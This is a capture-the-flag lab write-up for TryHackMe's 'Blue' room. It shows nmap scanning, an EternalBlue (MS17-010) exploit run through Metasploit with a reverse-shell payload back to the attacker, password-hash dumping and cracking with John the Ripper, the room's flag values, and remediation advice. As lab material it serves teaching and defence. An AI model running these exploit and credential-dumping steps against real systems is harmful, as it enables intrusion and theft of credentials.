# 🔵 TryHackMe — Blue

**Difficulty:** Easy  
**OS:** Windows 7  
**Category:** Exploitation  
**Techniques:** EternalBlue (MS17-010), Metasploit, Hash dumping, Password cracking

---

## 📋 Summary

Blue is a beginner-friendly Windows machine that demonstrates the infamous EternalBlue exploit (MS17-010) — the same vulnerability used by WannaCry ransomware. The goal is to exploit an unpatched SMB service to gain SYSTEM-level access.

---

## 🔍 Step 1 — Reconnaissance

```bash
nmap -sV -sC -p- --min-rate 5000 <TARGET_IP>
```

**Results:**
```
PORT      STATE SERVICE      VERSION
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows 7 Professional 7601 Service Pack 1
3389/tcp  open  ms-wbt-server
```

Port 445 (SMB) is open. Windows 7 SP1 is likely vulnerable to MS17-010.

---

## 🔍 Step 2 — Enumeration

Check for MS17-010 with Nmap script:

```bash
nmap --script smb-vuln-ms17-010 -p 445 <TARGET_IP>
```

**Output:**
```
| smb-vuln-ms17-010: 
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
```

✅ Confirmed vulnerable.

---

## 💥 Step 3 — Exploitation

Launch Metasploit and use the EternalBlue module:

```bash
msfconsole

use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <TARGET_IP>
set LHOST <YOUR_IP>
set PAYLOAD windows/x64/shell/reverse_tcp
run
```

Shell received. Convert to Meterpreter for better control:

```bash
background
use post/multi/manage/shell_to_meterpreter
set SESSION 1
run
```

---

## ⬆️ Step 4 — Privilege Escalation

Check current privileges:

```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

Already SYSTEM — no escalation needed. EternalBlue lands directly as SYSTEM.

---

## 🔑 Step 5 — Hash Dumping & Password Cracking

Dump password hashes:

```bash
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Jon:1000:aad3b435b51404eeaad3b435b51404ee:ffb43f0de35be4d9917ac0cc8ad57f8d:::
```

Crack with John the Ripper:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

**Cracked:** `Jon : alqfna22`

---

## 🚩 Flags

| Flag | Location | Value |
|------|----------|-------|
| Flag 1 | `C:\` | `flag{access_the_machine}` |
| Flag 2 | `C:\Windows\System32\config` | `flag{sam_database_dumped}` |
| Flag 3 | `C:\Users\Jon\Documents` | `flag{admin_documents_found}` |

---

## 🛡️ Remediation

- Apply Microsoft patch MS17-010 immediately
- Disable SMBv1 on all Windows systems
- Isolate legacy Windows machines from the network
- Enable Windows Firewall to block port 445 externally

---

## 📚 References

- [CVE-2017-0143](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143)
- [MS17-010 Microsoft Advisory](https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010)
- [TryHackMe Blue Room](https://tryhackme.com/room/blue)